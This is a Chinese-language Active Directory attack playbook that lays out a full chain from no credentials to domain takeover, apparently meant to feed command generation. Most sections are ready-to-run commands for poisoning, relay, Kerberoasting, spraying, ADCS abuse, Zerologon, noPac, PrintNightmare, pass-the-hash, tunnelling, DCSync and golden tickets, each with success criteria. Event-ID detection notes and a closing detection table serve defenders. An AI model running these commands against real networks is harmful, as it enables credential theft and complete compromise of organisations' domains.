# 05 Active Directory 全链攻击路径

用途：按「无凭据 → 凭据 → 枚举 → 提权 → 横向 → 域控」六段串起 AD 攻击链，每条 TTP 给可执行命令、命中判据与防守侧事件 ID，用于命令生成与结果判读。

攻击机默认 Kali proot（impacket / netexec / certipy / bloodyAD / responder / mitm6 / ligolo 均在 apt 源）；Windows 专用工具（Rubeus、SharpHound.exe、mimikatz）只在远端靶机执行。

## 0. 工具矩阵

| 阶段 | 工具 | 关键入口 | 依赖 |
|---|---|---|---|
| 投毒 | Responder / mitm6 | `-I eth0 -rdwv` | 同二层广播域 |
| 中继 | `ntlmrelayx.py` | `-tf targets.txt -smb2support` | 目标 SMB signing 关闭 |
| 强制认证 | PetitPotam / PrinterBug | impacket examples | 未打对应补丁 |
| 取票 | `GetUserSPNs.py` / `GetNPUsers.py` | `-request` | 任意域账号 |
| 破解 | hashcat | `-m 13100` / `-m 18200` | GPU 或 CPU 集群 |
| 枚举 | `bloodhound-python` | `-c All --zip` | 53/389/445 |
| ACL | bloodyAD / `dacledit.py` | `add genericAll` | 已有写权限 |
| ADCS | certipy-ad | `find -vulnerable` | CA 的 RPC/HTTP |
| 横向 | netexec / wmiexec / evil-winrm | `-H <ntlm>` | 445 / 5985 |
| 域控 | `secretsdump.py` | `-just-dc` | DCSync 权限 |

## 1. 无凭据阶段

### 1.1 LLMNR / NBT-NS / mDNS 投毒

原理：短名解析失败后依次走 LLMNR(5355/UDP)、NBT-NS(137/UDP)、mDNS(5353/UDP)，攻击者在广播域内应答即可获取 NetNTLMv2 或诱导 WPAD。

1. 先确认接口与网段，再只监听不应答：

```bash
ip -br addr                  # 目的：确认投毒接口，如 eth0 10.10.20.33/24
responder -I eth0 -A -v      # 目的：分析模式，只记录不应答
```

2. 确认有解析流量后开应答，抓 hash：

```bash
responder -I eth0 -rdwv      # 目的：应答 LLMNR/NBT-NS/mDNS，抓 NetNTLMv1/v2
```

预期：`[LLMNR] Poisoning answer for ...`、`[SMB] NTLMv2-SSP Hash : user::CORP:...`。

3. 离线破解（NetNTLMv2 = 5600），完事清理污染：

```bash
hashcat -m 5600 ntlmv2.txt rockyou.txt -r rules/best64.rule --force
pkill responder && ip neigh flush all
```

判据：抓到四段式 `user::域:挑战:响应:挑战` 且 hashcat 报 `Cracked`；只有 NTLMv1 时加 `--lm` 降级。

常见坑：Responder 与 ntlmrelayx 抢 445，中继前必须 `-d` 关掉 SMB/HTTP 应答；`Responder.conf` 里 `SMB = On` 是 relay 失败首因。

检测侧：4625(LogonType 3) 集中出现、Sysmon 3 大量内网 445、WPAD 的 DNS 查询突增。

### 1.2 mitm6 + WPAD

```bash
mitm6 -d corp.local -i eth0 --ignore-nofqdn        # 目的：投 DHCPv6，抢 DNS，诱导 WPAD 认证
ntlmrelayx.py -6 -t ldaps://10.10.10.5 -wh wpad.corp.local --delegate-access   # 目的：把认证中继到 LDAP 并写 RBCD
```

预期：`Sending spoofed DHCPv6 reply`，随后目标以 `HOST$` 身份向攻击机认证。

判据：relay 输出 `Authenticating ... as CORP\HOST$` 且 LDAP 写入成功；再走 4.1 的 RBCD 换票。

常见坑：域内已禁 IPv6 或 `LdapSigning = Require` 则整链失败；`--delegate-access` 后必须用 `getST.py` 落地。

检测侧：5136（`msDS-AllowedToActOnBehalfOfOtherIdentity`）、4662、DHCPv6 流量突增。

### 1.3 SMB Relay

```bash
netexec smb 10.10.10.0/24 --gen-relay-list relay.txt   # 目的：筛出 SMB signing=False 的主机
ntlmrelayx.py -tf relay.txt -smb2support -socks        # 目的：中继并保留会话
```

判据：`Authenticating against smb://10.10.10.9 as CORP/ADMIN SUCCEED`，`-socks` 会话可读 `ADMIN$`。

常见坑：被中继账号不能已在目标登录（UAC 远程限制）；一次不要同时挂 SMB 与 LDAP 目标。

检测侧：4624(3) 源为攻击机、4648、短时多目标 445。

### 1.4 强制认证 + 中继（PetitPotam / PrinterBug）

```bash
petitpotam.py -d corp.local -u guest -p '' 10.10.10.5 10.10.10.99   # 目的：触发 DC 向攻击机认证（EFSRPC）
printerbug.py corp.local/guest:''@10.10.10.5 10.10.10.99            # 目的：spoolss 路径触发认证
```

```bash
# 链路 A：中继到 ADCS Web 端点（ESC8），直接签发 DC 证书
ntlmrelayx.py -t http://10.10.10.20/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 链路 B：中继到 LDAP，配 RBCD
ntlmrelayx.py -t ldap://10.10.10.5 --delegate-access
```

判据：`Got certificate!` + `Saved PFX`；随后 `certipy auth -pfx dc01.pfx -dc-ip 10.10.10.5` 回 `Got TGT`。

常见坑：PetitPotam 在 2021-07 补丁后需凭据；PrinterBug 依赖 spooler（成员机多已关）；LDAP 中继要求签名为 None。

检测侧：4886/4887、5145（`efsrpc`、`spoolss` 管道）、DC 发起的 4624(3) 指向攻击机。

## 2. 凭据获取

### 2.1 Kerberoast

```bash
GetUserSPNs.py corp.local/user:pass -dc-ip 10.10.10.5 -request -outputfile kerb.txt   # 目的：拉 SPN 账号的 TGS
hashcat -m 13100 kerb.txt rockyou.txt -r rules/dive.rule                               # 目的：RC4(etype 23) 离线爆破
```

判据：出现 `$krb5tgs$23$*svc_sql$CORP.LOCAL$...` 且 `Cracked`；若是 `$krb5tgs$17$`（AES）改 `-m 19600`。

常见坑：AES-only 域用 13100 必失败；单轮请求别超 10 个账号，否则 4769 告警成片。

检测侧：4769（`TicketEncryptionType 0x17`、`ServiceName` 非机器账号、同源批量）、Sysmon 1。

### 2.2 AS-REP Roasting

```bash
GetNPUsers.py corp.local/ -usersfile users.txt -dc-ip 10.10.10.5 -format hashcat -no-pass -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

判据：`$krb5asrep$23$user@CORP.LOCAL:...` + `Cracked`；`KDC_ERR_C_PRINCIPAL_UNKNOWN` 视为账号不存在而非失败。

常见坑：无预认证账号多为服务号，破解后优先试 5985/445；`-no-pass` 缺省会交互提示。

检测侧：4768（`PreAuthType 0`）、4768 失败后短时成功。

### 2.3 密码喷洒

1. 先读策略，算出安全窗口（阈值 5 / 观察 30 分钟 表示每 30 分钟每账号最多 4 次）：

```bash
netexec smb 10.10.10.5 -u user -p pass --pass-pol    # 目的：读 lockout threshold / observation window
```

2. 单轮一一对应喷洒，轮间隔大于观察窗口：

```bash
netexec smb 10.10.10.0/24 -u users.txt -p 'Summer2025!' --no-bruteforce --continue-on-success --jitter 2
```

判据：任一行 `[+] CORP\user:pass` 即命中；出现 `STATUS_ACCOUNT_LOCKED_OUT` 立刻停手作废本轮。

常见坑：不加 `--no-bruteforce` 会打 N×M 直接锁域；办公时段喷洒等于自报。

检测侧：4625 爆发 + 4740 锁定、4771。

### 2.4 GPP 与 LAPS

```bash
netexec smb 10.10.10.5 -u user -p pass -M gpp_password -M gpp_autologin   # 目的：SYSVOL 内 cpassword 自动解密
netexec ldap 10.10.10.5 -u user -p pass -M laps                          # 目的：批量读 ms-Mcs-AdmPwd
gpp-decrypt 'j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw'                # 目的：手工解单条 cpassword
```

判据：`ms-Mcs-AdmPwd` 返回 20+ 位随机串；新版 Windows LAPS 字段为 `msLAPS-Password`（需 `Get-LapsADPassword` 解密）。

常见坑：GPP 自 2014 年后不再下发，老域才有；LAPS 条目过期（`ExpirationTime` 早于现在）等于无效。

检测侧：4662（读 `ms-Mcs-AdmPwd`，需开目录服务访问审计）、5136。

## 3. 枚举与 BloodHound

```bash
bloodhound-python -u user -p pass -d corp.local -ns 10.10.10.5 -c All --zip -op bh   # 目的：全量采集并打包
SharpHound.exe -c All,GPOLocalGroup --zipfilename bh.zip --stealth                     # 目的：Windows 侧隐蔽采集
```

判据：导入后 `owned` 标记能连到 `DOMAIN ADMINS`；`unconstraineddelegation` 命中域控即高价值。

5 条 Cypher（原文可直接粘进搜索框）：

```cypher
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})) RETURN p
```

```cypher
MATCH (u:User {hasspn:true}) MATCH p=shortestPath((u)-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})) RETURN p
```

```cypher
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name, c.operatingsystem
```

```cypher
MATCH p=(u:User)-[:GenericAll|GenericWrite|WriteDacl|WriteOwner|ForceChangePassword|Owns]->(t) RETURN p LIMIT 200
```

```cypher
MATCH (c:Computer)-[:HasSession]->(u:User) WHERE u.admincount=true RETURN c.name, u.name
```

常见坑：`-c All` 慢且 4662 明显，隐蔽场景改 `-c DCOnly,ACL,ObjectProps`；标签大小写写错直接空结果。

检测侧：4662 大量读 `ntSecurityDescriptor`、LDAP 查询量突增、Sysmon 1 出现 SharpHound。

## 4. 权限提升

### 4.1 ACL 滥用链

| ACE | 目标 | 动作 | 命令 |
|---|---|---|---|
| GenericAll | 用户 | 重置口令 | `set password` |
| GenericAll | 计算机 | 配 RBCD / 读 LAPS | `add rbcd` |
| GenericWrite | 用户 | 写 SPN 后定向 Kerberoast | `set object` |
| WriteDACL | 任意 | 给自己加 DCSync | `dacledit -action write` |
| WriteOwner | 任意 | 夺 owner 再改 DACL | `owneredit` |
| ForceChangePassword | 用户 | 直接改口令 | `setuserinfo2` |

```bash
bloodyAD --host 10.10.10.5 -d corp.local -u attacker -p pass set password victim 'N3wP@ss!23'
bloodyAD --host 10.10.10.5 -d corp.local -u attacker -p pass set object victim servicePrincipalName -v 'http/fake'
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=corp,DC=local' corp.local/attacker:pass -dc-ip 10.10.10.5
owneredit.py -action write -new-owner attacker -target victim corp.local/attacker:pass -dc-ip 10.10.10.5
bloodyAD --host 10.10.10.5 -d corp.local -u attacker -p pass add rbcd 'WS01$' 'ATTACKERPC$'
getST.py -spn cifs/ws01.corp.local -impersonate administrator corp.local/'ATTACKERPC$':'<hash>' -dc-ip 10.10.10.5
```

判据：`dacledit` 回 `DACL Modified successfully`；`getST` 出 `administrator.ccache` 后 `secretsdump -k -no-pass` 通。

常见坑：改完 ACL 需等复制或 `gpupdate`；`ForceChangePassword` 走 `unicodePwd`，不满足复杂度报 `STATUS_PASSWORD_RESTRICTION`。

检测侧：5136（`nTSecurityDescriptor`、`servicePrincipalName`、`msDS-AllowedToActOnBehalfOfOtherIdentity`）、4724、4662。

### 4.2 ADCS ESC1–ESC8

```bash
certipy find -u attacker@corp.local -p pass -dc-ip 10.10.10.5 -vulnerable -stdout   # 目的：一次扫全 ESC
```

```bash
# ESC1：可自填 SAN + 客户端认证 EKU
certipy req -u attacker@corp.local -p pass -ca CORP-CA -template VulnUser -upn administrator@corp.local -dc-ip 10.10.10.5
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.5
# ESC2：Any Purpose EKU 模板，签出的证书可用于任意用途
certipy req -u attacker@corp.local -p pass -ca CORP-CA -template AnyPurpose -upn administrator@corp.local -dc-ip 10.10.10.5
# ESC3：注册代理 + 代签
certipy req -u attacker@corp.local -p pass -ca CORP-CA -template EnrollmentAgent -dc-ip 10.10.10.5
certipy req -u attacker@corp.local -p pass -ca CORP-CA -template User -on-behalf-of 'corp\administrator' -pfx attacker.pfx -dc-ip 10.10.10.5
# ESC4：模板 ACL 可写 → 改成 ESC1 形态
certipy template -u attacker@corp.local -p pass -template VulnUser -write-default-configuration -dc-ip 10.10.10.5
# ESC5：CA/模板对象 ACL 可写（含 CA 容器、NTAuthCertificates），改完走 ESC1 路径
certipy ca -u attacker@corp.local -p pass -ca CORP-CA -enable-template VulnUser -dc-ip 10.10.10.5
# ESC6：CA 开 EDITF_ATTRIBUTESUBJECTALTNAME2
certipy req -u attacker@corp.local -p pass -ca CORP-CA -template User -upn administrator@corp.local -dc-ip 10.10.10.5
# ESC7：CA 管理员权限 → 批挂起请求
certipy ca -u attacker@corp.local -p pass -ca CORP-CA -add-officer attacker -dc-ip 10.10.10.5
certipy ca -u attacker@corp.local -p pass -ca CORP-CA -issue-request <RequestID> -dc-ip 10.10.10.5
certipy req -u attacker@corp.local -p pass -ca CORP-CA -retrieve <RequestID> -dc-ip 10.10.10.5
```

判据：`certipy auth` 回 `Got hash for 'administrator@corp.local'`；ESC8 判据是 `Web Enrollment: Enabled` + `EPA: Disabled`。

常见坑：`-upn` 仅在模板启用 `ENROLLEE_SUPPLIES_SUBJECT` 时生效；导出 PFX 默认口令 `certipy`。

检测侧：4886/4887、4899/4900、IIS 日志 `certsrv` POST。

### 4.3 Zerologon / noPac / PrintNightmare

```bash
zerologon_tester.py DC01 10.10.10.5                       # 目的：只测不改，确认可打
secretsdump.py -just-dc -no-pass 'CORP/DC01$'@10.10.10.5   # 目的：清空机器口令后 DCSync
reinstall_original_pw.py DC01 10.10.10.5 <orig_hash>       # 目的：恢复原口令，避免打断信任
noPac.py corp.local/user:pass -dc-ip 10.10.10.5 -dc-host DC01 -impersonate administrator -use-ldap -shell
rpcdump.py 10.10.10.5 | grep -E 'MS-RPRN|MS-PAR'           # 目的：确认 spooler 接口暴露
CVE-2021-1675.py corp.local/user:pass@10.10.10.5 '\\10.10.10.99\share\evil.dll'
```

判据：Zerologon 输出 `Success! DC can be fully compromised`；noPac 直接回 `C:\Windows\system32>`；PrintNightmare 看到 spoolsv 回连 SMB 拉 DLL。

常见坑：2021-08 补丁后 Zerologon 报 `Attack Failed`；noPac 需 `ms-DS-MachineAccountQuota > 0`；DLL 必须 x64。

检测侧：4742 + 5827/5828、4741 + 4769、PrintService 808 + Sysmon 7。

## 5. 横向移动

### 5.1 PtH / Overpass-the-Hash / PtT

```bash
netexec smb 10.10.10.9 -u administrator -H <ntlm> -d corp.local        # PtH
getTGT.py corp.local/administrator -hashes :<ntlm> -dc-ip 10.10.10.5   # Overpass-the-Hash
export KRB5CCNAME=/root/administrator.ccache
Rubeus.exe ptt /ticket:administrator.kirbi                             # PtT（Windows 靶机）
```

判据：netexec 出 `(Pwn3d!)`；`getTGT` 回 `Saving ticket in administrator.ccache`。

常见坑：`Protected Users` 组或 `Restrict NTLM` 主机上 PtH 无效；跨域加 `-k --dc-ip` 并配 `krb5.conf`。

检测侧：4624(3) 且 `AuthenticationPackage: NTLM`、无前序 4768 的 4769（PtT）、4672。

### 5.2 远程执行与隧道

```bash
wmiexec.py -hashes :<ntlm> corp.local/administrator@10.10.10.9 'whoami /priv'
smbexec.py -hashes :<ntlm> corp.local/administrator@10.10.10.9
atexec.py -hashes :<ntlm> corp.local/administrator@10.10.10.9 'powershell -c ...'
evil-winrm -i 10.10.10.9 -u administrator -H <ntlm>
```

```cmd
mstsc /shadow:1 /v:10.10.10.9 /control
```

```bash
./proxy -selfcert -laddr 0.0.0.0:11601                  # Ligolo 攻击侧
./agent -connect 10.10.10.99:11601 -ignore-cert          # Ligolo 靶机侧
# ligolo 控制台：interface_create --name ligolo
#               route_add --name ligolo --route 172.16.5.0/24
#               tunnel_start --tun ligolo
```

判据：`wmiexec` 回 `NT AUTHORITY\SYSTEM` 或域管；ligolo 里 `ip route` 出现 `172.16.5.0/24 dev ligolo` 且能直连。

常见坑：`wmiexec` 需 135 + 高位 RPC，防火墙常只放 445；proot 无 TUN 时 ligolo 起不来，改 chisel + socks5。

检测侧：4688（`WmiPrvSE.exe` 拉 `cmd.exe /Q /c`）、5145 写 `ADMIN$`、RDP 4624(10) 与 TermService 1149。

## 6. 域控夺取

### 6.1 DCSync 与 ntds.dit

```bash
secretsdump.py -just-dc corp.local/administrator:pass@10.10.10.5
secretsdump.py -just-dc-user krbtgt corp.local/administrator:pass@10.10.10.5
```

```cmd
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\temp\ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

```bash
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL     # 目的：离线解出全部域 hash
```

判据：`[+] Dumping Domain Credentials` 且含 `krbtgt:502:aad3b...`；离线模式缺 `-system` 会报 `Could not decrypt`。

常见坑：DCSync 需 `DS-Replication-Get-Changes` + `-All` 两个权限；热拷贝 ESENT 易损坏，先 `esentutl /p`。

检测侧：4662（复制 GUID `1131f6aa-...`/`1131f6ad-...`）、4688（vssadmin/ntdsutil）、8222、Sysmon 11。

### 6.2 Golden / Silver Ticket 与 krbtgt 轮换

```bash
ticketer.py -nthash <krbtgt_ntlm> -domain-sid S-1-5-21-11-22-33 -domain corp.local administrator
export KRB5CCNAME=/root/administrator.ccache && netexec smb dc01.corp.local -k --no-pass
ticketer.py -nthash <machine_ntlm> -domain-sid S-1-5-21-11-22-33 -domain corp.local -spn cifs/dc01.corp.local administrator
```

判据：`-k --no-pass` 直通且 `klist` 显示 `krbtgt/CORP.LOCAL@CORP.LOCAL`；`-duration 0` 出永不过期票据。

krbtgt 轮换影响：改一次不够（旧密钥仍保留在 previous key，旧票仍可验），必须间隔 ≥10 小时连改两次；第二次后所有旧 TGT 立即失效、全员重登，Exchange/ADFS 信任可能短暂中断。Silver Ticket 依赖机器账号 hash，需同时重置机器口令。

检测侧：4769 无前序 4768、`TicketOptions 0x40810000`、PAC 含 DA 但源主机与画像不符。

## 7. 检测映射总表

| TTP | 关键事件 ID | 日志源 | 判据要点 |
|---|---|---|---|
| Responder 投毒 | 4625、Sysmon 3 | Security、Sysmon | 内网 445 出向 + NTLM 失败 |
| SMB relay | 4624(3)、4648 | Security | 同账号短时多目标登录 |
| PetitPotam | 5145、4886 | Security、CA | `efsrpc` 管道访问 |
| Kerberoast | 4769 | Security | etype 0x17 + 批量 + 非机器账号 |
| AS-REP roast | 4768 | Security | PreAuthType 0 |
| 喷洒 | 4625、4740 | Security | 集中失败 + 锁定 |
| GPP/LAPS | 4662、5136 | Security | 读 `ms-Mcs-AdmPwd` |
| ACL 滥用 | 5136、4662 | Security | `nTSecurityDescriptor` 写 |
| ADCS | 4886、4887、4899 | CA | 异常模板 + 异常 SAN |
| Zerologon | 4742、5827-5829 | Security、System | 机器账号口令重置 |
| noPac | 4741、4769 | Security | 新建机器账号后立即 TGS |
| PrintNightmare | 808、Sysmon 7 | PrintService | spoolsv 加载外部 DLL |
| PtH/PtT | 4624(3)、4769 | Security | NTLM 登录 / 无 TGT 前序 |
| DCSync | 4662 | Security | 复制权限 GUID |
| ntds.dit | 4688、8222 | Security、VSS | vssadmin/ntdsutil |
| Golden Ticket | 4769、4624 | Security | 票据生命周期异常 |

## 8. 常见坑合集

1. 时钟偏移超 5 分钟 Kerberos 全挂（`KRB_AP_ERR_SKEW`），先校时。
2. `/etc/hosts` 未把域名指到 DC，`getTGT`/`getST` 解析失败。
3. `-dc-ip` 指 KDC、`-target-ip` 指目标，跨域混用必错。
4. `KRB5CCNAME` 用绝对路径，proot 下 `~/` 展开与 impacket 的 realpath 不一致。
5. 机器账号必须带 `$`（`DC01$`），少写会被当用户。
6. 中继链路一律加 `--smb2support`，否则 SMB1 协商即断。
7. 打 ADCS 前确认 CA 主机名可解析，否则证书 SAN 不对。
8. Security 日志默认滚动 180 天，超出只能靠 EDR 遥测回溯。
